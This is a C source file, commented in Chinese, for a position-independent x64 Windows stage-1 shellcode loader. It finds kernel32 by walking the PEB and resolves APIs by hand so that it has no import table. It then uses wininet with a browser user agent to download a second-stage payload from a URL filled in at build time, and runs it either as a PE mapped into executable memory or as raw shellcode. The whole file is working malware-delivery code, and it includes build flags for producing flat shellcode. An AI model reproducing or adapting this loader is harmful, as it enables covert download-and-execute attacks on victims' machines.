// stage1.c —— 极简 x64 分阶段加载器（无 CRT / 无导入表 / 位置无关）
//
// 编译期由生成器替换 URLSTRING；运行时:
//   1) PEB 走链取 kernel32，解析导出表拿 LoadLibraryA/GetProcAddress/VirtualAlloc/CreateThread
//   2) LoadLibraryA(wininet.dll) 拉取 URL 指向的 stage-2（PE 或裸 shellcode）
//   3) stage-2 是 PE 就内存映射（重定位/IAT/入口线程，Go 运行时栈桩），否则直接执行
//
// 构建: x86_64-w64-mingw32-gcc -Os -nostdlib -nostartfiles -nodefaultlibs \
//       -fno-builtin -fno-stack-protector -fno-asynchronous-unwind-tables \
//       -Wl,--entry=sc_entry -Wl,-T,sc.ld -Wl,--oformat=binary -o stage1.bin stage1.c
//
// 产物是一段平坦的 PIC 机器码，入口在偏移 0，可被任意 shellcode loader 直接执行。

typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;
typedef long long i64;

#define MEM_COMMIT 0x1000
#define MEM_RESERVE 0x2000
#define PAGE_RWX 0x40
#define PAGE_RW 0x04

#define INTERNET_OPEN_TYPE_PRECONFIG 0
#define INTERNET_FLAG_RELOAD 0x80000000u
#define INTERNET_FLAG_NO_CACHE_WRITE 0x04000000u

#define STAGE_URL "URLSTRING"
#define STAGE_CAP (64u * 1024u * 1024u)

static u64 rd64(const void *p) { return *(const volatile u64 *)p; }
static u32 rd32(const void *p) { return *(const volatile u32 *)p; }
static u16 rd16(const void *p) { return *(const volatile u16 *)p; }

static void *my_memcpy(void *d, const void *s, u64 n) {
    u8 *dd = (u8 *)d;
    const u8 *ss = (const u8 *)s;
    u64 i;
    for (i = 0; i < n; i++) dd[i] = ss[i];
    return d;
}

static void *my_memset(void *d, int c, u64 n) {
    u8 *dd = (u8 *)d;
    u64 i;
    for (i = 0; i < n; i++) dd[i] = (u8)c;
    return d;
}

static int str_eq(const char *a, const char *b) {
    while (*a && *b) {
        if (*a != *b) return 0;
        a++;
        b++;
    }
    return *a == *b;
}

static int u16_ieq_ascii(const u16 *s, u32 bytes, const char *a) {
    u32 n = bytes / 2, i;
    for (i = 0; i < n; i++) {
        u16 c = s[i];
        char d = a[i];
        if (!d) return 0;
        if (c >= 'A' && c <= 'Z') c = (u16)(c + 32);
        if (d >= 'A' && d <= 'Z') d = (char)(d + 32);
        if (c != (u16)(u8)d) return 0;
    }
    return a[n] == 0;
}

static u64 find_kernel32(void) {
    u64 peb, ldr, head, cur;
    __asm__("movq %%gs:0x60, %0" : "=r"(peb));
    if (!peb) return 0;
    ldr = rd64((void *)(peb + 0x18));
    if (!ldr) return 0;
    head = ldr + 0x10;
    cur = rd64((void *)head);
    while (cur && cur != head) {
        u16 len = rd16((void *)(cur + 0x58));
        u64 buf = rd64((void *)(cur + 0x60));
        u64 base = rd64((void *)(cur + 0x30));
        if (buf && base && u16_ieq_ascii((const u16 *)buf, len, "kernel32.dll")) return base;
        cur = rd64((void *)cur);
    }
    return 0;
}

static u64 get_proc(u64 base, const char *name) {
    u8 *p = (u8 *)base;
    u32 lf, exp, nnames, i;
    u8 *nt, *ed;
    u32 *funcs, *names;
    u16 *ords;
    if (!p) return 0;
    if (rd16(p) != 0x5A4D) return 0;
    lf = rd32(p + 0x3C);
    nt = p + lf;
    if (rd32(nt) != 0x00004550) return 0;
    exp = rd32(nt + 0x88);
    if (!exp) return 0;
    ed = p + exp;
    nnames = rd32(ed + 0x18);
    funcs = (u32 *)(p + rd32(ed + 0x1C));
    names = (u32 *)(p + rd32(ed + 0x20));
    ords = (u16 *)(p + rd32(ed + 0x24));
    for (i = 0; i < nnames; i++) {
        const char *nm = (const char *)(p + names[i]);
        if (str_eq(nm, name)) return (u64)(p + funcs[ords[i]]);
    }
    return 0;
}

// 这些指针指向 Windows API，必须用 ms_abi（RCX/RDX/R8/R9 传参）。
// 用 Linux gcc 编译成平坦 shellcode 时，ms_abi 属性保证调用约定正确。
#define MS __attribute__((ms_abi))

typedef void *(MS *fn_alloc)(void *, u64, u32, u32);
typedef void *(MS *fn_thread)(void *, u64, void *, void *, u32, u32 *);
typedef void *(MS *fn_ll)(const char *);
typedef u64 (MS *fn_gp)(void *, const char *);

typedef void *(MS *fn_iopen)(const char *, u32, const char *, const char *, u32);
typedef void *(MS *fn_iopenurl)(void *, const char *, const char *, u32, u32, u64);
typedef int (MS *fn_iread)(void *, void *, u32, u32 *);
typedef int (MS *fn_iclose)(void *);

static int run_stage2(u8 *img, u32 len, fn_alloc valloc, fn_thread cthread,
                      fn_ll ll, fn_gp gp) {
    u32 lf, ep, soi, soh, dd, imp, rel, relsz, i;
    u64 ib;
    u8 *nt, *mapped;
    i64 delta = 0;

    if (len >= 2 && img[0] == 'M' && img[1] == 'Z') {
        lf = rd32(img + 0x3C);
        if (lf + 0x100 >= len) return -1;
        nt = img + lf;
        if (rd32(nt) != 0x00004550) return -1;
        if (rd16(nt + 24) != 0x20B) return -1;
        ep = rd32(nt + 24 + 16);
        ib = rd64(nt + 24 + 24);
        soi = rd32(nt + 24 + 56);
        soh = rd32(nt + 24 + 60);
        dd = 24 + 112;
        imp = rd32(nt + dd + 8);
        rel = rd32(nt + dd + 40);
        relsz = rd32(nt + dd + 44);
        if (soi == 0 || soi > 256u * 1024u * 1024u) return -1;

        mapped = (u8 *)valloc((void *)ib, soi, MEM_COMMIT | MEM_RESERVE, PAGE_RWX);
        if (!mapped) {
            mapped = (u8 *)valloc(0, soi, MEM_COMMIT | MEM_RESERVE, PAGE_RWX);
            if (!mapped) return -1;
            delta = (i64)(u64)mapped - (i64)ib;
        }

        if (soh > len) soh = len;
        my_memcpy(mapped, img, soh);

        {
            u16 nsec = rd16(nt + 6);
            u16 optsz = rd16(nt + 20);
            u8 *sec = nt + 24 + optsz;
            for (i = 0; i < nsec; i++) {
                u32 va = rd32(sec + i * 40 + 12);
                u32 rsz = rd32(sec + i * 40 + 16);
                u32 rp = rd32(sec + i * 40 + 20);
                u32 n;
                if (!rsz || !rp || rp >= len || va >= soi) continue;
                n = rsz;
                if (rp + n > len) n = len - rp;
                if (va + n > soi) n = soi - va;
                my_memcpy(mapped + va, img + rp, n);
            }
        }

        if (delta && rel && relsz) {
            u32 pos = 0;
            while (pos + 8 <= relsz) {
                u32 bva = rd32(mapped + rel + pos);
                u32 bsz = rd32(mapped + rel + pos + 4);
                u32 off;
                if (bsz < 8) break;
                for (off = 8; off + 2 <= bsz; off += 2) {
                    u16 ent = rd16(mapped + rel + pos + off);
                    u32 typ = ent >> 12;
                    u32 ofs = ent & 0xFFF;
                    u64 tgt;
                    if (typ == 0) continue;
                    if (typ != 10) continue;
                    tgt = (u64)(mapped + bva + ofs);
                    if (bva + ofs + 8 > soi) continue;
                    *(u64 *)tgt = (u64)((i64)(*(u64 *)tgt) + delta);
                }
                pos += bsz;
            }
        }

        if (imp) {
            u32 pos = imp;
            while (pos + 20 <= soi) {
                u32 oft = rd32(mapped + pos);
                u32 nameRva = rd32(mapped + pos + 12);
                u32 ft = rd32(mapped + pos + 16);
                u32 thunk;
                const char *dll;
                void *h;
                u32 k;
                if (!oft && !nameRva && !ft) break;
                dll = (const char *)(mapped + nameRva);
                h = (void *)ll(dll);
                if (!h) return -1;
                thunk = oft ? oft : ft;
                for (k = 0; ; k++) {
                    u64 v = rd64(mapped + thunk + k * 8);
                    void *pr;
                    if (!v) break;
                    if (v >> 63) pr = (void *)gp(h, (const char *)(u64)(v & 0xFFFF));
                    else pr = (void *)gp(h, (const char *)(mapped + (u32)(v & 0x7FFFFFFF) + 2));
                    if (!pr) return -1;
                    *(u64 *)(mapped + ft + k * 8) = (u64)pr;
                }
                pos += 20;
            }
        }

        {
            u8 *stub = (u8 *)valloc(0, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_RWX);
            static const u8 code[] = {
                0x48, 0x83, 0xEC, 0x38,
                0x48, 0xC7, 0x04, 0x24, 0x00, 0x00, 0x00, 0x00,
                0x48, 0xC7, 0x44, 0x24, 0x08, 0x00, 0x00, 0x00, 0x00,
                0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0,
                0xFF, 0xE0
            };
            u64 entry = (u64)(mapped + ep);
            u8 buf[sizeof(code)];
            if (!stub) return -1;
            my_memcpy(buf, code, sizeof(code));
            for (i = 0; i < 8; i++) buf[23 + i] = (u8)(entry >> (i * 8));
            my_memcpy(stub, buf, sizeof(buf));
            cthread(0, 0, stub, 0, 0, 0);
        }
        return 0;
    }

    {
        u8 *mem = (u8 *)valloc(0, len, MEM_COMMIT | MEM_RESERVE, PAGE_RWX);
        if (!mem) return -1;
        my_memcpy(mem, img, len);
        cthread(0, 0, mem, 0, 0, 0);
    }
    return 0;
}

__attribute__((section(".text.sc_entry"), noreturn, used))
void sc_entry(void) {
    u64 k32 = find_kernel32();
    fn_ll ll;
    fn_gp gp;
    fn_alloc valloc;
    fn_thread cthread;
    void *wininet;
    fn_iopen iopen;
    fn_iopenurl iopenurl;
    fn_iread iread;
    fn_iclose iclose;
    void *hnet;
    void *hurl;
    u8 *buf;
    u32 total = 0;

    if (!k32) goto spin;
    ll = (fn_ll)get_proc(k32, "LoadLibraryA");
    gp = (fn_gp)get_proc(k32, "GetProcAddress");
    valloc = (fn_alloc)get_proc(k32, "VirtualAlloc");
    cthread = (fn_thread)get_proc(k32, "CreateThread");
    if (!ll || !gp || !valloc || !cthread) goto spin;

    wininet = (void *)ll("wininet.dll");
    if (!wininet) goto spin;
    iopen = (fn_iopen)gp(wininet, "InternetOpenA");
    iopenurl = (fn_iopenurl)gp(wininet, "InternetOpenUrlA");
    iread = (fn_iread)gp(wininet, "InternetReadFile");
    iclose = (fn_iclose)gp(wininet, "InternetCloseHandle");
    if (!iopen || !iopenurl || !iread) goto spin;

    buf = (u8 *)valloc(0, STAGE_CAP, MEM_COMMIT | MEM_RESERVE, PAGE_RW);
    if (!buf) goto spin;

    hnet = iopen("Mozilla/5.0 (Windows NT 10.0; Win64; x64)", INTERNET_OPEN_TYPE_PRECONFIG, 0, 0, 0);
    if (!hnet) goto spin;
    hurl = iopenurl(hnet, STAGE_URL, 0, 0,
                    INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hurl) goto spin;

    for (;;) {
        u32 got = 0;
        if (!iread(hurl, buf + total, 65536, &got)) break;
        if (!got) break;
        total += got;
        if (total + 65536 >= STAGE_CAP) break;
    }
    if (total < 64) goto spin;

    run_stage2(buf, total, valloc, cthread, ll, gp);

spin:
    for (;;) {
        __asm__ volatile("pause");
    }
}
